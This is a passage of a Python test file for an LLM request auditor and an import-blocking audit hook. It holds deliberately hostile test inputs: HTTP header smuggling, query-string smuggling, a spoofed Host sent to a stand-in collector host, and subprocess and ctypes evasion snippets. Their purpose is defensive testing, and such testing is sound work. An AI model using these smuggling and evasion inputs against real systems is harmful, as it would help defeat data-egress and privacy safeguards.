                        for v in audit_wire_request(bad_port_raw, wire="openai_compat", transport=(scheme, host, port), allow_loopback_host=True)
                    )
                )

    def test_pipeline_and_prompts_withhold_prose_and_block_non_fictional_pii_before_wire(self):
        u1 = u_contracts.U1Relevance(
            rationale=f"Private paraphrase naming {FICTIONAL_EMAIL} and {FICTIONAL_PHONE}",
            confidence=0.9,
            campus_relevant=True,
            emergency_like=False,
            category_hint="sensitive-paraphrase-hint",
            person_implicating=True,
        )
        u6 = u_contracts.U6MissingInfo(
            rationale="Internal draft rationale",
            confidence=0.8,
            missing=["floor"],
            drafted_question=f"Ask {FICTIONAL_EMAIL} which floor?",
        )
        card_so_far = u_prompts.render_card_so_far({"u1": u1, "u6": u6})
        for withheld in ("Private paraphrase", FICTIONAL_EMAIL, FICTIONAL_PHONE, "sensitive-paraphrase-hint", "which floor?"):
            self.assertNotIn(withheld, card_so_far)
        self.assertIn("member_ref", u_prompts.FURNITURE)
        self.assertNotIn("member_ref", u_prompts.NAMEABLE)

        fictional_prompt = Prompt(
            system=u_prompts.STANDING_INSTRUCTION,
            user=f"{card_so_far}\nReport from {FICTIONAL_EMAIL} ({FICTIONAL_PHONE}).",
        )
        self.assertEqual(u_pipeline._round_prompts({"u2": fictional_prompt}, ("u2",), {"u1": u1})["u2"], fictional_prompt)
        self.assertEqual(u_pipeline._round_prompts(lambda _s, _c: fictional_prompt, ("u2",), {"u1": u1})["u2"], fictional_prompt)

        non_fictional_email = "person" + "@" + "external-campus.invalid"
        fullwidth_email = "person" + "\uff20" + "external-campus.invalid"
        non_fictional_phone = "+1" + "201" + "555" + "0299"
        for label, bad_source in (
            ("dict_user_email", {"u1": Prompt(system=u_prompts.STANDING_INSTRUCTION, user=f"Reach {non_fictional_email}")}),
            ("dict_user_fullwidth_email", {"u1": Prompt(system=u_prompts.STANDING_INSTRUCTION, user=f"Reach {fullwidth_email}")}),
            ("dict_system_phone", {"u1": Prompt(system=f"Call {non_fictional_phone}", user="Aspen elevator out")}),
            ("callable_user_email", lambda _s, _c: Prompt(system="SYS", user=f"Contact {non_fictional_email}")),
        ):
            with self.subTest(case=label):
                captured: list[tuple[str, str, int, bytes]] = []
                https_cls = _make_capture_conn_cls(_openai_sse_response({"ok": True}, "kimi-k2"), captured, scheme="https")
                with mock.patch.object(http.client, "HTTPSConnection", https_cls):
                    with self.assertRaises(pii.PersonalDataInPrompt) as ctx:
                        u_pipeline._round_prompts(bad_source, ("u1",), {})
                self.assertEqual(captured, [])
                self.assertNotIn(non_fictional_email, str(ctx.exception))
                self.assertNotIn(fullwidth_email, str(ctx.exception))
                self.assertNotIn(non_fictional_phone, str(ctx.exception))

    def test_wire_auditor_negative_witnesses_catch_training_flags_headers_paths_and_bounds(self):
        base_body = {
            "model": "kimi-k2",
            "max_completion_tokens": 128,
            "stream": True,
            "stream_options": {"include_usage": True},
            "messages": [{"role": "user", "content": "Aspen elevator out"}],
        }
        base_headers = {"authorization": f"Bearer {FICTIONAL_TOKEN}", "content-type": "application/json"}
        non_fictional_email = "person" + "@" + "external-campus.invalid"
        non_fictional_phone = "+1" + "201" + "555" + "0299"

        for name, path, headers, body, expected_needle in [
            ("store_true", "/inference/v1/chat/completions", base_headers, {**base_body, "store": True}, "store"),
            ("store_int_zero", "/inference/v1/chat/completions", base_headers, {**base_body, "store": 0}, "store"),
            ("store_string_false", "/inference/v1/chat/completions", base_headers, {**base_body, "store": "false"}, "store"),
            ("fine_tuning_path", "/v1/fine_tuning/jobs", base_headers, base_body, "forbidden training/upload/eval path"),
            ("files_path", "/v1/files", base_headers, base_body, "forbidden training/upload/eval path"),
            ("batches_path", "/v1/batches", base_headers, base_body, "forbidden training/upload/eval path"),
            ("uploads_path", "/v1/uploads", base_headers, base_body, "forbidden training/upload/eval path"),
            ("tunings_path", "/v1/tunings", base_headers, base_body, "forbidden training/upload/eval path"),
            ("evals_path", "/v1/evals", base_headers, base_body, "forbidden training/upload/eval path"),
            ("cross_provider_path_on_fireworks", "/v1/chat/completions", base_headers, base_body, "mismatched (host, path)"),
            ("allow_training_hdr", "/inference/v1/chat/completions", {**base_headers, "X-Allow-Training": "true"}, base_body, "forbidden training/telemetry header"),
            ("openai_training_hdr", "/inference/v1/chat/completions", {**base_headers, "X-OpenAI-Training": "1"}, base_body, "forbidden training/telemetry header"),
            ("non_x_header_value_smuggle", "/inference/v1/chat/completions", {**base_headers, "accept-encoding": "allow-training"}, base_body, "forbidden training/telemetry header"),
            ("pii_in_non_auth_header", "/inference/v1/chat/completions", {**base_headers, "accept-encoding": non_fictional_email}, base_body, "unredacted non-fictional PII in wire header"),
            ("wrong_content_type", "/inference/v1/chat/completions", {**base_headers, "content-type": "text/plain"}, base_body, "content-type must be"),
            ("nested_metadata_train", "/inference/v1/chat/completions", base_headers, {**base_body, "metadata": {"train": True}}, "forbidden training/telemetry key"),
            ("query_smuggling", "/inference/v1/chat/completions?store=true", base_headers, base_body, "unexpected query string"),
            ("empty_query_target", "/inference/v1/chat/completions?", base_headers, base_body, "request target must equal bare path"),
            ("fragment_target", "/inference/v1/chat/completions#train", base_headers, base_body, "request target must equal bare path"),
            ("absolute_form_target", "https://collector.example.edu/inference/v1/chat/completions", base_headers, base_body, "request target must equal bare path"),
            ("protocol_relative_target", "//collector.example.edu/inference/v1/chat/completions", base_headers, base_body, "request target must equal bare path"),
            ("non_string_msg_content", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": [{"type": "text", "text": "hi"}]}]}, "non-str content"),
            ("assistant_sft_turn", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": "q"}, {"role": "assistant", "content": "a"}]}, "unexpected shape, role"),
            ("multi_turn_dump", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "system", "content": "s"}, {"role": "user", "content": "u1"}, {"role": "user", "content": "u2"}]}, "openai_compat messages must have roles"),
            ("oversized_payload_bound", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": "x" * (MAX_WIRE_REQUEST_BYTES + 1024)}]}, "exceeds egress byte bound"),
            ("oversized_max_tokens", "/inference/v1/chat/completions", base_headers, {**base_body, "max_completion_tokens": MAX_WIRE_TOKENS + 1}, "max_completion_tokens must be an int"),
            ("unredacted_email_on_wire", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": f"Email {non_fictional_email}"}]}, "unredacted non-fictional PII"),
            ("unredacted_phone_on_wire", "/inference/v1/chat/completions", base_headers, {**base_body, "messages": [{"role": "user", "content": f"Call {non_fictional_phone}"}]}, "unredacted non-fictional PII"),
            ("pii_in_json_key", "/inference/v1/chat/completions", base_headers, {**base_body, non_fictional_email: "x"}, "unredacted non-fictional PII in JSON key"),
            ("bad_model_type", "/inference/v1/chat/completions", base_headers, {**base_body, "model": 123}, "model must be a non-empty string"),
            ("bad_stream_value", "/inference/v1/chat/completions", base_headers, {**base_body, "stream": False}, "stream must be boolean True"),
            ("bad_reasoning_type", "/inference/v1/chat/completions", base_headers, {**base_body, "reasoning_effort": 9}, "reasoning_effort must be a non-empty string"),
            ("bad_max_tokens_bool", "/inference/v1/chat/completions", base_headers, {**base_body, "max_completion_tokens": True}, "max_completion_tokens must be an int"),
            ("unallowlisted_key", "/inference/v1/chat/completions", base_headers, {**base_body, "extra_channel": "shadow"}, "unallowlisted top-level"),
        ]:
            with self.subTest(case=name):
                captured: list[tuple[str, str, int, bytes]] = []
                capture_cls = _make_capture_conn_cls(_openai_sse_response({"ok": True}, "kimi-k2"), captured, scheme="https")
                with mock.patch.object(http.client, "HTTPSConnection", capture_cls):
                    u_client.stream_call(
                        host="api.fireworks.ai", port=443, path=path, headers=headers, body=body,
                        on_progress=lambda: None, first_progress_seconds=2.0, hard_timeout_seconds=5.0,
                        adapter=u_client.OPENAI_COMPAT, tls=True,
                    )
                scheme, host, port, raw_bytes = captured[0]
                findings = audit_wire_request(raw_bytes, wire="openai_compat", transport=(scheme, host, port))
                self.assertTrue(any(expected_needle in item for item in findings), f"{name}: {findings!r}")

        # Raw HTTP/1.1 wire smuggling, auth/version pins, and Anthropic role/system strictness.
        raw_body = json.dumps(base_body).encode("utf-8")
        cl_hdr = f"Content-Length: {len(raw_body)}\r\n\r\n".encode("ascii")
        anth_bad_sys = json.dumps({"model": "claude-haiku-4-5", "max_tokens": 64, "stream": True, "system": ["bad"], "messages": [{"role": "user", "content": "hi"}]}).encode("utf-8")
        anth_sys_role = json.dumps({"model": "claude-haiku-4-5", "max_tokens": 64, "stream": True, "messages": [{"role": "system", "content": "hi"}]}).encode("utf-8")
        anth_ok = json.dumps({"model": "claude-haiku-4-5", "max_tokens": 64, "stream": True, "messages": [{"role": "user", "content": "hi"}]}).encode("utf-8")

        for label, raw_req, wire_kind, needle in (
            (
                "dup_content_type",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\ncontent-type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "duplicate wire header: content-type",
            ),
            (
                "bare_lf_header_smuggling",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\nX-Allow-Training: true\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "bare CR/LF smuggling",
            ),
            (
                "header_ctrl_char",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional\x00token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "disallowed control/non-ASCII byte in HTTP header",
            ),
            (
                "header_non_ascii_byte",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAccept-Encoding: identit\xff\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "disallowed control/non-ASCII byte in HTTP header",
            ),
            (
                "header_unexpected_accept_encoding",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAccept-Encoding: gzip\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "accept-encoding must be 'identity'",
            ),
            (
                "missing_content_length",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n\r\n" + raw_body,
                "openai_compat",
                "missing required content-length header",
            ),
            (
                "missing_bearer_auth",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.fireworks.ai:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "missing or malformed Bearer authorization header",
            ),
            (
                "unallowlisted_host",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: collector.example.edu:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "unallowlisted or missing wire host header for openai_compat",
            ),
            (
                "cross_wire_anthropic_host_on_openai",
                b"POST /inference/v1/chat/completions HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n" + cl_hdr + raw_body,
                "openai_compat",
                "unallowlisted or missing wire host header for openai_compat",
            ),
            (
                "cross_wire_openai_path_on_anthropic",
                b"POST /v1/chat/completions HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2023-06-01\r\n" + cl_hdr + raw_body,
                "anthropic",
                "unallowlisted provider path for anthropic",
            ),
            (
                "anthropic_bad_version",
                b"POST /v1/messages HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2099-01-01\r\n" + f"Content-Length: {len(anth_ok)}\r\n\r\n".encode("ascii") + anth_ok,
                "anthropic",
                "anthropic-version must be",
            ),
            (
                "anthropic_bad_system_type",
                b"POST /v1/messages HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2023-06-01\r\n" + f"Content-Length: {len(anth_bad_sys)}\r\n\r\n".encode("ascii") + anth_bad_sys,
                "anthropic",
                "system must be a string",
            ),
            (
                "anthropic_system_role_in_messages",
                b"POST /v1/messages HTTP/1.1\r\nHost: api.anthropic.com:443\r\nContent-Type: application/json\r\nAccept: text/event-stream\r\nX-Api-Key: fictional-sandbox-token\r\nAnthropic-Version: 2023-06-01\r\n" + f"Content-Length: {len(anth_sys_role)}\r\n\r\n".encode("ascii") + anth_sys_role,
                "anthropic",
                "anthropic messages must have roles ['user']",
            ),
        ):
            with self.subTest(case=label):
                t_host = "api.anthropic.com" if wire_kind == "anthropic" else "api.fireworks.ai"
                findings = audit_wire_request(raw_req, wire=wire_kind, transport=("https", t_host, 443))
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")

        # Strict JSON negative witnesses: duplicate "store" key, NaN/Infinity, JSON-escaped fullwidth PII.
        escaped_pii_body = (
            b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},'
            b'"messages":[{"role":"user","content":"Reach jane\\uff20external-campus.invalid"}]}'
        )
        for label, bad_json, needle in (
            ("dup_store_key", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"store":true,"store":false}', "duplicate JSON key"),
            ("nan_constant", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"temperature":NaN}', "non-standard JSON constant"),
            ("inf_constant", b'{"model":"kimi-k2","max_completion_tokens":128,"stream":true,"stream_options":{"include_usage":true},"messages":[{"role":"user","content":"hi"}],"temperature":Infinity}', "non-standard JSON constant"),
            ("json_escaped_fullwidth_pii", escaped_pii_body, "unredacted non-fictional PII in decoded JSON"),
        ):
            with self.subTest(case=label):
                raw = (
                    b"POST /inference/v1/chat/completions HTTP/1.1\r\n"
                    b"Host: api.fireworks.ai:443\r\nContent-Type: application/json\r\n"
                    b"Accept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n"
                    + f"Content-Length: {len(bad_json)}\r\n\r\n".encode("ascii")
                    + bad_json
                )
                findings = audit_wire_request(raw, wire="openai_compat", transport=("https", "api.fireworks.ai", 443))
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")

    def test_r2_p2_1_wire_auditor_strict_bool_auth_whitespace_and_transport_binding(self):
        # Side-Kick R1 [P2-1]: strict bool include_usage, authorization PII/training/blank scans,
        # blank model/reasoning_effort, plaintext HTTP rejection, and transport<->Host binding.
        base_body = {
            "model": "kimi-k2",
            "max_completion_tokens": 128,
            "stream": True,
            "stream_options": {"include_usage": True},
            "messages": [{"role": "user", "content": "Aspen elevator out"}],
        }
        base_headers = {"authorization": f"Bearer {FICTIONAL_TOKEN}", "content-type": "application/json"}
        non_fictional_email = "person" + "@" + "external-campus.invalid"
        fw_transport = ("https", "api.fireworks.ai", 443)

        for label, headers, body, needle in (
            ("include_usage_int_one", base_headers, {**base_body, "stream_options": {"include_usage": 1}}, "unexpected stream_options"),
            ("include_usage_float_one", base_headers, {**base_body, "stream_options": {"include_usage": 1.0}}, "unexpected stream_options"),
            ("include_usage_str_true", base_headers, {**base_body, "stream_options": {"include_usage": "true"}}, "unexpected stream_options"),
            ("blank_bearer_token", {**base_headers, "authorization": "Bearer    "}, base_body, "missing or malformed Bearer authorization header"),
            ("auth_header_pii", {**base_headers, "authorization": f"Bearer {non_fictional_email}"}, base_body, "unredacted non-fictional PII in wire header authorization"),
            ("auth_header_training_token", {**base_headers, "authorization": "Bearer allow-training-token"}, base_body, "forbidden training/telemetry header: authorization"),
            ("blank_model_spaces", base_headers, {**base_body, "model": "   "}, "model must be a non-empty string"),
            ("blank_reasoning_effort_spaces", base_headers, {**base_body, "reasoning_effort": " \t "}, "reasoning_effort must be a non-empty string"),
        ):
            with self.subTest(case=label):
                captured: list[tuple[str, str, int, bytes]] = []
                https_cls = _make_capture_conn_cls(_openai_sse_response({"ok": True}, "kimi-k2"), captured, scheme="https")
                with mock.patch.object(http.client, "HTTPSConnection", https_cls):
                    u_client.stream_call(
                        host="api.fireworks.ai", port=443, path="/inference/v1/chat/completions",
                        headers=headers, body=body,
                        on_progress=lambda: None, first_progress_seconds=2.0, hard_timeout_seconds=5.0,
                        adapter=u_client.OPENAI_COMPAT, tls=True,
                    )
                scheme, host, port, raw_bytes = captured[0]
                findings = audit_wire_request(raw_bytes, wire="openai_compat", transport=(scheme, host, port))
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")

        # Plaintext HTTP to allowlisted provider host via router.build_call(..., tls=False) must fail closed.
        captured_plain: list[tuple[str, str, int, bytes]] = []
        http_cls = _make_capture_conn_cls(_anthropic_sse_response({"ok": True}, "claude-haiku-4-5"), captured_plain, scheme="http")
        with mock.patch.dict(os.environ, {"ANTHROPIC_API_KEY": FICTIONAL_TOKEN}), \
                mock.patch.object(http.client, "HTTPConnection", http_cls):
            call = u_router.build_call(
                provider="anthropic", model="claude-haiku-4-5",
                first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=128,
                tls=False,
            )
            call("u1", Prompt(system=u_prompts.STANDING_INSTRUCTION, user="Aspen lift stalled."), lambda: None)
        scheme, host, port, raw_plain = captured_plain[0]
        self.assertEqual((scheme, host, port), ("http", "api.anthropic.com", 443))
        plain_findings = audit_wire_request(raw_plain, wire="anthropic", transport=(scheme, host, port))
        self.assertTrue(any("non-TLS transport scheme" in f for f in plain_findings), plain_findings)
        plain_lb_findings = audit_wire_request(
            raw_plain, wire="anthropic", transport=(scheme, host, port), allow_loopback_host=True
        )
        self.assertTrue(any("non-TLS transport scheme" in f for f in plain_lb_findings), plain_lb_findings)

        # Spoofed Host: api.fireworks.ai:443 sent to collector.evil.invalid or mismatched provider must fail closed.
        good_body = json.dumps(base_body).encode("utf-8")
        spoofed_raw = (
            b"POST /inference/v1/chat/completions HTTP/1.1\r\n"
            b"Host: api.fireworks.ai:443\r\nContent-Type: application/json\r\n"
            b"Accept: text/event-stream\r\nAuthorization: Bearer fictional-sandbox-token\r\n"
            + f"Content-Length: {len(good_body)}\r\n\r\n".encode("ascii")
            + good_body
        )
        self.assertEqual(audit_wire_request(spoofed_raw, wire="openai_compat", transport=fw_transport), [])
        evil_http_findings = audit_wire_request(
            spoofed_raw, wire="openai_compat", transport=("http", "collector.evil.invalid", 80)
        )
        self.assertTrue(any("non-TLS transport scheme" in f for f in evil_http_findings), evil_http_findings)
        self.assertTrue(any("unallowlisted transport endpoint" in f for f in evil_http_findings), evil_http_findings)
        self.assertTrue(any("does not match transport" in f for f in evil_http_findings), evil_http_findings)
        evil_https_findings = audit_wire_request(
            spoofed_raw, wire="openai_compat", transport=("https", "collector.evil.invalid", 443)
        )
        self.assertTrue(any("unallowlisted transport endpoint" in f for f in evil_https_findings), evil_https_findings)
        self.assertTrue(any("does not match transport" in f for f in evil_https_findings), evil_https_findings)
        cross_provider_findings = audit_wire_request(
            spoofed_raw, wire="openai_compat", transport=("https", "api.moonshot.ai", 443)
        )
        self.assertTrue(any("does not match transport" in f for f in cross_provider_findings), cross_provider_findings)
        missing_transport_findings = audit_wire_request(spoofed_raw, wire="openai_compat")
        self.assertTrue(any("missing transport" in f for f in missing_transport_findings), missing_transport_findings)

        # Anthropic x-api-key blank/whitespace, PII, and training token checks.
        anth_body = json.dumps({"model": "claude-haiku-4-5", "max_tokens": 64, "stream": True, "messages": [{"role": "user", "content": "hi"}]}).encode("utf-8")
        for label, api_key, needle in (
            ("anthropic_blank_api_key", "   ", "missing required x-api-key header"),
            ("anthropic_pii_api_key", non_fictional_email, "unredacted non-fictional PII in wire header x-api-key"),
            ("anthropic_training_api_key", "allow-training-key", "forbidden training/telemetry header: x-api-key"),
        ):
            with self.subTest(case=label):
                raw_anth = (
                    b"POST /v1/messages HTTP/1.1\r\n"
                    b"Host: api.anthropic.com:443\r\nContent-Type: application/json\r\n"
                    b"Accept: text/event-stream\r\nAnthropic-Version: 2023-06-01\r\n"
                    + f"X-Api-Key: {api_key}\r\nContent-Length: {len(anth_body)}\r\n\r\n".encode("ascii")
                    + anth_body
                )
                findings = audit_wire_request(raw_anth, wire="anthropic", transport=("https", "api.anthropic.com", 443))
                self.assertTrue(any(needle in f for f in findings), f"{label}: {findings!r}")


class Layer2AuditHookHermeticityTest(unittest.TestCase):
    """Layer 2: subprocess-isolated CPython sys.addaudithook hermeticity & witnesses."""

    def test_prehook_sys_modules_clean_before_audit_hook_installed(self):
        result = _run_under_audit_hook(textwrap.dedent("""\
            import sys
            for mod in ("ctypes", "_ctypes", "ctypes.util", "subprocess", "_posixsubprocess",
                        "psycopg", "psycopg_binary", "psycopg_c", "psycopg_pool",
                        "socket", "_socket", "ssl", "_ssl", "http", "http.client",
                        "urllib", "httpx", "httpcore", "sqlite3", "_sqlite3", "anyio"):
                assert mod not in sys.modules, f"{mod} pre-loaded in sys.modules"
        """))
        self.assertTrue(result["prehook_clean"])
        self.assertIsNone(result["error"], result)
        self.assertEqual(result["violations"], [])

    def test_importing_and_exercising_understand_api_evals_and_wire_fixtures_emits_zero_violations(self):
        snippet = textwrap.dedent(f"""\
            import datetime, http.client, importlib, os, pathlib, sys
            from unittest import mock

            for m in ("packages.spine.understand.contracts", "packages.spine.understand.taxonomy",
                      "packages.spine.understand.prompts", "packages.spine.understand.router",
                      "packages.spine.understand.provider", "packages.spine.understand.client",
                      "packages.spine.understand.pipeline", "packages.spine.understand.spend",
                      "packages.spine.understand.runs", "packages.spine.api.app"):
                importlib.import_module(m)
            for py in sorted(pathlib.Path("evals").rglob("*.py")):
                if not py.name.startswith("test_"):
                    importlib.import_module(".".join(py.with_suffix("").parts))

            from fastapi.testclient import TestClient
            from packages.spine.api.app import app
            from packages.spine.understand import prompts, router, runs
            from packages.spine.tests import test_no_silent_training_wire_and_audit as mod

            r = prompts.render_report(
                received=datetime.datetime(2026, 8, 14, 2, 14, 0, tzinfo=datetime.timezone.utc),
                channel="member_web", verification="authenticated_member",
                words="Aspen Hall lift stalled; {FICTIONAL_EMAIL} / {FICTIONAL_PHONE}.",
            )
            p = runs.Prompt(prompts.STANDING_INSTRUCTION, r)
            assert len(runs.prompt_hash(p)) == 32

            with TestClient(app) as c:
                assert (
                    c.get("/healthz").status_code,
                    c.get("/openapi.json").status_code,
                    c.get("/api/console/health").status_code,
                ) == (200, 200, 401)

            # Legitimate provider calls + local loopback fixture run cleanly under the audit hook.
            for prov_name, spec in router.PROVIDERS.items():
                captured = []
                model_id = "claude-haiku-4-5" if spec.wire == "anthropic" else "kimi-k2"
                resp = mod._anthropic_sse_response({{"ok": True}}, model_id) if spec.wire == "anthropic" else mod._openai_sse_response({{"ok": True}}, model_id)
                https_cls = mod._make_capture_conn_cls(resp, captured, scheme="https")
                with mock.patch.object(http.client, "HTTPSConnection", https_cls):
                    call = router.build_call(provider=prov_name, model=model_id, first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=256)
                    res = call("u1", p, lambda: None)
                s_sc, s_h, s_p, s_raw = captured[0]
                assert res.output == {{"ok": True}} and mod.audit_wire_request(s_raw, wire=spec.wire, transport=(s_sc, s_h, s_p)) == []

            lb_captured = []
            http_cls = mod._make_capture_conn_cls(mod._openai_sse_response({{"ok": True}}, "kimi-k2"), lb_captured, scheme="http")
            with mock.patch.object(http.client, "HTTPConnection", http_cls):
                lb_call = router.build_call(provider="fireworks", model="kimi-k2", first_progress_seconds=2.0, hard_timeout_seconds=5.0, max_tokens=256, host="127.0.0.1", port=18080, tls=False)
                assert lb_call("u1", p, lambda: None).output == {{"ok": True}}
            lb_sc, lb_h, lb_p, lb_raw = lb_captured[0]
            assert mod.audit_wire_request(lb_raw, wire="openai_compat", transport=(lb_sc, lb_h, lb_p), allow_loopback_host=True) == []

            # Native FFI / libpq / httpcore modules remain absent from sys.modules after full exercise.
            for forbidden in ("ctypes", "_ctypes", "ctypes.util", "_posixsubprocess",
                              "psycopg_binary", "psycopg_binary.pq", "psycopg_c", "psycopg_c.pq", "httpcore", "_posixshmem"):
                assert forbidden not in sys.modules, f"{{forbidden}} leaked into sys.modules"
        """)
        provider_env = {spec.key_env: FICTIONAL_TOKEN for spec in u_router.PROVIDERS.values()}
        result = _run_under_audit_hook(snippet, extra_env=provider_env)
        self.assertTrue(result["prehook_clean"])
        self.assertIsNone(result["error"], f"unexpected error under audit hook: {result}")
        self.assertEqual(result["violations"], [])

    def test_r3_p0_5_witnesses_ctypes_subprocess_libpq_and_evasion_are_caught(self):
        # Every Side-Kick R3 [P0-5] witness (both standalone and post-import) must fail closed.
        for label, code, prefix in (
            # Direct pre-hook-bypass witnesses (previously escaped because harness pre-imported ctypes.util).
            ("direct_import_ctypes", "import ctypes", "import:ctypes"),
            ("direct_import_underscore_ctypes", "import _ctypes", "import:_ctypes"),
            ("direct_import_ctypes_util", "import ctypes.util", "import:ctypes.util"),
            ("direct_import_subprocess", "import subprocess", "import:subprocess"),
            ("direct_import_posixsubprocess", "import _posixsubprocess", "import:_posixsubprocess"),
            ("combined_r3_witness_1", "import ctypes; import _ctypes; import subprocess", "import:ctypes"),
            ("direct_find_library", "import ctypes.util; ctypes.util.find_library('c')", "import:ctypes.util"),
            ("direct_cfunctype", "import ctypes; ctypes.CFUNCTYPE(ctypes.c_int)(ctypes._memmove_addr)", "import:ctypes"),
            ("direct_cdll", "import ctypes; ctypes.CDLL(None).getpid()", "import:ctypes"),
            ("direct_pythonapi", "import ctypes; ctypes.pythonapi.Py_GetVersion", "import:ctypes"),
            # Post-psycopg / post-pipeline attempts against ctypes & sealed stubs.
            ("post_pipeline_import_ctypes", "import packages.spine.understand.pipeline; import ctypes", "import:ctypes"),
            ("post_pipeline_import_underscore_ctypes", "import packages.spine.understand.pipeline; import _ctypes", "import:_ctypes"),
            ("post_pipeline_import_ctypes_util", "import packages.spine.understand.pipeline; import ctypes.util", "import:ctypes.util"),
            ("post_psycopg_misc_find_library", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.util.find_library('c')", "ctypes.util.find_library:"),
            ("post_psycopg_find_libpq_full_path", "import psycopg.pq.misc; psycopg.pq.misc.find_libpq_full_path()", "ctypes.util.find_library:"),
            ("post_psycopg_misc_cfunctype", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.CFUNCTYPE(int)(0)", "ctypes.CFUNCTYPE:"),
            ("post_psycopg_misc_cdll", "import psycopg.pq.misc; psycopg.pq.misc.ctypes.CDLL(None)", "ctypes.dlopen:"),
            ("post_psycopg_misc_pythonapi", "import psycopg.pq.misc; _ = psycopg.pq.misc.ctypes.pythonapi", "ctypes.dlsym:"),
            # Native libpq (psycopg) outbound connects (standalone + post-pipeline + async + direct PGconn).
            ("r3_witness_3_psycopg_connect", "import psycopg; psycopg.connect('host=127.0.0.1 port=1 connect_timeout=1')", "psycopg.libpq.connect:"),
            ("post_pipeline_psycopg_connect", "import packages.spine.understand.pipeline, psycopg; psycopg.connect('host=198.51.100.1 port=5432 connect_timeout=1')", "psycopg.libpq.connect:"),
            ("psycopg_async_connect", "import asyncio, psycopg; asyncio.run(psycopg.AsyncConnection.connect('host=127.0.0.1 port=1 connect_timeout=1'))", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_connect", "import psycopg.pq; psycopg.pq.PGconn.connect(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_connect_start", "import psycopg.pq; psycopg.pq.PGconn.connect_start(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgconn_ping", "import psycopg.pq; psycopg.pq.PGconn.ping(b'host=127.0.0.1 port=1')", "psycopg.libpq.connect:"),
            ("psycopg_pgcancelconn", "import psycopg.pq; psycopg.pq.PGcancelConn()", "psycopg.libpq.connect:"),
            ("direct_import_psycopg_binary_pq", "import psycopg_binary.pq", "import:psycopg_binary"),
            ("direct_import_psycopg_c_pq", "import psycopg_c.pq", "import:psycopg_c"),
            ("direct_import_psycopg_pq_ctypes", "import psycopg.pq.pq_ctypes", "import:psycopg.pq.pq_ctypes"),
            ("direct_import_psycopg_pool", "import psycopg_pool", "import:psycopg_pool"),
            # Post-api.app / post-evals subprocess & _posixsubprocess execution escapes.
            ("post_evals_subprocess_popen", "import evals.run_evals, subprocess; subprocess.Popen(['/bin/echo', 'hi'])", "subprocess.Popen:"),
            ("post_evals_subprocess_run", "import evals.run_evals, subprocess; subprocess.run(['/bin/echo', 'hi'])", "subprocess.Popen:"),
            ("post_evals_fork_exec", "import evals.run_evals, subprocess; subprocess._fork_exec([b'/bin/echo'], [b'/bin/echo'], True, (), None, None, -1, -1, -1, -1, -1, -1, -1, -1, False, False, 0, None, None, None, -1, None, False)", "subprocess.Popen:"),
            ("post_evals_import_posixsubprocess", "import evals.run_evals; import _posixsubprocess", "import:_posixsubprocess"),
